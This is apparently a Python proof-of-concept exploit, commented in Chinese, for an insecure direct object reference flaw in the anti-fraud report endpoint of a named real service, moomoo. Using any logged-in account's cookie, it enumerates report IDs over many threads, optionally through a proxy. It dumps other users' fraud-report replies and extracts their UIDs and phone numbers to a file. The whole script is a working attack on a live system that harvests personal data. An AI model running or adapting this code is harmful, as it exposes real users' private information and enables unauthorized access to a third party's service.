#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
anti-fraud.moomoo.com 举报详情 IDOR 枚举
GET /api/get-report-detail?id=N 只校验登录态，不校验记录归属。

用法:
  python moomoo_antifraud_report_detail_idor.py --cookie "..." --start 1 --end 300
  python moomoo_antifraud_report_detail_idor.py --cookie "..." --self-check

输出: 每行一条 JSON -> detail_dump.jsonl
"""
import argparse
import json
import re
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests

BASE = "https://anti-fraud.moomoo.com"
LIST_API = BASE + "/api/get-report-record-list?page=0&page_size=5"
DETAIL_API = BASE + "/api/get-report-detail?id={id}"

HEADERS = {
    "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                   "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"),
    "Accept": "application/json, text/plain, */*",
    "Referer": BASE + "/",
}

# 从 reply_info 里抽 PII：昵称+uid / 电话号码
RE_UID = re.compile(r"[(（]\s*(\d{6,12})\s*[)）]")
RE_PHONE = re.compile(r"\+?\d{1,3}[\s\-]?\(?\d{1,4}\)?[\s\-]?\d{3,4}[\s\-]?\d{3,5}")


def make_session(cookie: str, proxy: str = ""):
    s = requests.Session()
    # 平台出口代理/系统代理干扰时，显式传 --proxy，否则关掉环境代理
    s.trust_env = False
    s.headers.update(HEADERS)
    if cookie:
        s.headers["Cookie"] = cookie
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def self_check(s):
    """对照实验：当前账号自己有多少条举报记录。"""
    r = s.get(LIST_API, timeout=20)
    print("[*] GET /api/get-report-record-list ->", r.status_code, r.text[:400])
    try:
        j = r.json()
        total = j.get("data", {}).get("page", {}).get("total_count")
        print("[*] 本人举报记录 total_count =", total)
        return total
    except Exception:
        return None


def anon_check():
    """无 Cookie 对照：应返回 code=10888 Not Login，证明只需任意登录态。"""
    s = make_session("")
    r = s.get(DETAIL_API.format(id=9), timeout=20)
    print("[*] 匿名 GET /api/get-report-detail?id=9 ->", r.status_code, r.text[:200])


def fetch_one(s, rid, timeout=20):
    try:
        r = s.get(DETAIL_API.format(id=rid), timeout=timeout)
        j = r.json()
        data = j.get("data") or {}
        reply = data.get("reply_info") or ""
        return {
            "id": rid,
            "http": r.status_code,
            "code": j.get("code"),
            "reply_info": reply,
            "uids": sorted(set(RE_UID.findall(reply))) if reply else [],
            "phones": sorted(set(RE_PHONE.findall(reply))) if reply else [],
            "fraud_target": data.get("fraud_target", ""),
            "len": len(reply),
        }
    except Exception as e:
        return {"id": rid, "error": repr(e)}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cookie", default="", help="登录态 Cookie 串")
    ap.add_argument("--start", type=int, default=1)
    ap.add_argument("--end", type=int, default=300)
    ap.add_argument("--workers", type=int, default=8)
    ap.add_argument("--sleep", type=float, default=0.05, help="每请求间隔(秒)")
    ap.add_argument("--proxy", default="", help="如 http://127.0.0.1:7890")
    ap.add_argument("--out", default="detail_dump.jsonl")
    ap.add_argument("--self-check", action="store_true", help="只做本人记录对照 + 匿名对照")
    args = ap.parse_args()

    if not args.cookie and not args.self_check:
        print("[-] 需要 --cookie（任意可登录 moomoo 账号）")
        return 1

    s = make_session(args.cookie, args.proxy)
    if args.self_check:
        self_check(s)
        anon_check()
        return 0

    total = self_check(s)
    anon_check()
    print("[*] 开始枚举 id %d..%d" % (args.start, args.end))

    hits, nonempty, all_uids, all_phones = 0, 0, set(), set()
    with open(args.out, "a", encoding="utf-8") as f, \
         ThreadPoolExecutor(max_workers=args.workers) as ex:
        futs = {}
        for rid in range(args.start, args.end + 1):
            futs[ex.submit(fetch_one, s, rid)] = rid
            time.sleep(args.sleep)
        for fu in as_completed(futs):
            rec = fu.result()
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
            hits += 1
            if rec.get("reply_info"):
                nonempty += 1
                all_uids.update(rec.get("uids") or [])
                all_phones.update(rec.get("phones") or [])
                print("[+] id=%-5s len=%-4s %s" % (
                    rec["id"], rec["len"], rec["reply_info"][:90].replace("\n", " ")))

    print("\n==== 汇总 ====")
    print("本人 total_count : %s" % total)
    print("请求数           : %d" % hits)
    print("reply_info 非空  : %d" % nonempty)
    print("他人 uid 去重    : %d -> %s" % (len(all_uids), sorted(all_uids)[:30]))
    print("电话/号码片段    : %d -> %s" % (len(all_phones), sorted(all_phones)[:20]))
    print("结果文件         : %s" % args.out)
    return 0


if __name__ == "__main__":
    sys.exit(main())